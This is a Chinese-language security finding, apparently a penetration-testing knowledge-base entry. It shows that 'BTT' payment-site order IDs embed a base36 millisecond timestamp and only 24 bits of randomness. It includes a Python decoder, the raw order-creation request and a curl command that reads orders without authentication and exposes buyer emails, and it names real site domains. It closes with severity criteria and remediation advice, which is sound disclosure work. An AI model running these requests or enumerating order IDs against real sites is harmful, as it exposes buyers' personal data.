# BTT 系订单号结构反解：`BTT` + base36(createdAt 毫秒) 8 位 + 6 位 hex

## 一、结论（一句话）
订单号不是高熵随机串：
```
BTT + base36(createdAt 毫秒).toUpperCase()  → 恰好 8 位  +  6 位十六进制（24bit 随机）
└ 固定 3 位 ─┴──────── 定长、零随机、可无歧义反解 ────────┘  └─ 仅 16^6 = 16,777,216 种 ─┘
```
总长 17 位、全大写。即订单号本身以明文形式泄露**精确到毫秒的下单时刻**。

## 二、实测反解（3/3 吻合）
| 订单号 | 中段 | base36 解码 | 响应 createdAt | 一致 |
|---|---|---|---|---|
| BTTMWCE91G645E7B4 | MWCE91G6 | 1794418175382 | 1794418175382 | ✅ |
| BTTMWCD8GCC845B66 | MWCD8GCC | 1794416468412 | 1794416468412 | ✅ |
| BTTMWCEK44O06C836 | MWCEK44O | 1794418692072 | 1794418692072 | ✅ |

生成侧原文：
```http
POST /api/pay/orders HTTP/2
Host: <target>
Content-Type: application/json

{"productId":"chatgpt-plus","quantity":1,"method":"bsc",
 "contact":"probe@example.com","email":"probe@example.com",
 "orderProof":"ord-<一次性凭证>"}
```
```json
HTTP/2 200 / 1248B
{"order":{"id":"BTTMWCE91G645E7B4","createdAt":1794418175382,"expiresAt":1794419075382,
 "status":"pending","amountUsdt":18.84,"totalPriceCny":125,"userId":null,
 "notify":{"to":"<站方内部邮箱>","status":"queued"}},"orderProof":"ord-ff703d5f..."}
```
注意 `userId:null` —— 订单不与账号绑定，归属仅靠请求体 contact，读侧天然无归属校验。

## 三、解码实现（本地、零发包）
```python
def b36(s):
    v = 0
    for c in s:
        v = v * 36 + int(c, 36)
    return v

def parse_btt_order_id(oid: str):
    assert len(oid) == 17 and oid.startswith("BTT"), oid
    return {
        "created_at_ms": b36(oid[3:11]),   # 中段 8 字符
        "rand_tail_hex": oid[11:],         # 6 位 hex = 24bit
        "rand_space":     16 ** 6,
    }
```

## 四、熵对比 / 影响模型
- 若按「6 位字母数字」直觉估计：`36^6 = 2,176,782,336`（21.8 亿）
- 实际随机段是 6 位**十六进制**：`16^6 = 16,777,216`（1677 万），比直觉低 **1/130** 量级
- 中段 8 字符**零随机性**，只编码毫秒时间戳；同一毫秒内多单共享同一前缀（这只反映时间窗相邻，不能据此遍历相邻单号）

**关键边界（别过度定级）**：完整 17 位单号**不可盲扫** —— 36^6/毫秒 × 时间窗的串行枚举不可行。
风险成立的前提是「单号前缀/截断值经业务渠道泄露」：分享链接 `/pay?query=`、客服截图、订单通知邮件、页面 Referer。
此时攻击面从「持有即凭证」弱化为「半持有 + 1677 万候选可枚举」。

**定级口径**：
- 只有结构可预测（读侧有鉴权）→ low
- 结构可预测 + 读侧零鉴权可读全量 PII（见下）→ medium
- 再加「读侧无限速」或「公开播报可批量拿单号」→ 可上调 high
- 实测证据：读侧 6 连读未触发 429，但**并发阈值未测**，故本环境按 medium

## 五、闭合链：读侧零鉴权（同族已实测）
```bash
# 零 Cookie / 零 Authorization / 零 orderProof
curl -sS -k --noproxy '*' -A "$UA" "https://<target>/api/pay/orders/BTTMWCE91G645E7B4"
# → 200 / 1244B
# {"order":{"id":"...","createdAt":...,"status":"pending",
#   "email":"<买方邮箱>","contact":"<买方邮箱>",
#   "amountUsdt":18.84,"totalPriceCny":125,
#   "chain":{"address":"0x835c...4ba0"},
#   "notify":{"to":"<站方内部通知邮箱>","status":"sent","mode":"smtp"}}}
```
⇒ 枚举成功一次即等同于读取买方 PII + 站方内部通知邮箱。
（读侧完整方法论与阴性对照见 kb#27536；同族实例 bitiantian.xyz 与 btt66.com 均已核对同一单号结构。）

## 六、判据（三条同时成立才报）
1. 反解：`b36(order_id[3:11]) == order.createdAt`，且至少 3 个样本吻合（单样本可能撞巧）
2. 位宽：尾部为 6 位十六进制（不是 6 位字母数字），即随机空间 16^6
3. 放大路径：存在只暴露前缀/截断单号的业务面，或读侧零鉴权/弱鉴权

## 七、常见失败原因
- 订单号长度不是 17 / 前缀不是 `BTT` → 不同站群，本结构不适用（先看 2~3 个真实单号再下结论）
- 中段反解不吻合 → 该实例时间戳有固定偏移或加盐；用 3 单拟合 `b36(mid) - createdAt` 的常数差
- 尾部含非 hex 字符（g-z）→ 说明是 36 进制而非 16 进制，随机空间回到 21.8 亿，本条不成立
- 读侧 401/403 → 只剩"结构可预测"半条，降级到 low，不要按"可枚举读全量"报
- 建单 400（缺 orderProof / 过期）→ 重取 `/api/pay/config`；不影响主判据，已有真实单号可直接打读侧
- 走代理导致响应被改写或流量未录制 → `--noproxy '*'` 或 `requests.Session().trust_env=False`

## 八、修复建议
1. 订单号改为**全量 CSPRNG**（≥64bit）或 HMAC(secret, seq) 不可逆编码，不要内嵌时间戳
2. 若业务需要时间可读性，把时间放在单独的、非凭证性字段里
3. 对外展示/分享链接一律使用与订单号解耦的短期 token，而不是截断单号
4. 订单详情必须绑定会话或签名 token（同族问题见 kb#27536 / kb#27585）